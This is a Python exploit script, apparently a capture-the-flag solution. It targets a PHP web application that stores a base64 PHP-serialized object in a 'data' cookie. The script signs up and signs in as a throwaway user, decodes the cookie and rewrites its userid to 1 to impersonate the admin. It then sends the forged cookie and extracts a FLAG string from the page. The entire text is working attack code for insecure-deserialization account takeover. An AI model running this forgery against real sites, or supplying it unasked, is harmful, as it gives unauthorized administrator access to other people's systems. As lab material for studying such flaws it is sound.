import base64, re, sys, urllib.request, urllib.parse, uuid
base = sys.argv[1].rstrip('/')

class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None
op = urllib.request.build_opener(NoRedir)

def post(path, d):
    try:
        return op.open(base + path, data=urllib.parse.urlencode(d).encode())
    except urllib.error.HTTPError as e:
        return e

user = "u" + uuid.uuid4().hex[:8]
post("/sign-up.php", {"username": user, "password": "pw"})
r = post("/sign-in.php", {"username": user, "password": "pw"})
cookie = re.search(r"data=([^;\s]+)", " ".join(r.headers.get_all("Set-Cookie") or [])).group(1)
ser = base64.b64decode(urllib.parse.unquote(cookie)).decode()
print("own cookie:", ser)
# insecure deserialization: the data cookie is trusted; set userid to 1 (admin, oldest account)
forged = re.sub(r's:6:"userid";(i:\d+|s:\d+:"\d+")', 's:6:"userid";i:1', ser)
req = urllib.request.Request(base + "/index.php", headers={"Cookie": "data=" + urllib.parse.quote(base64.b64encode(forged.encode()).decode())})
txt = urllib.request.urlopen(req).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt[:2000])
sys.exit(0 if m else 1)
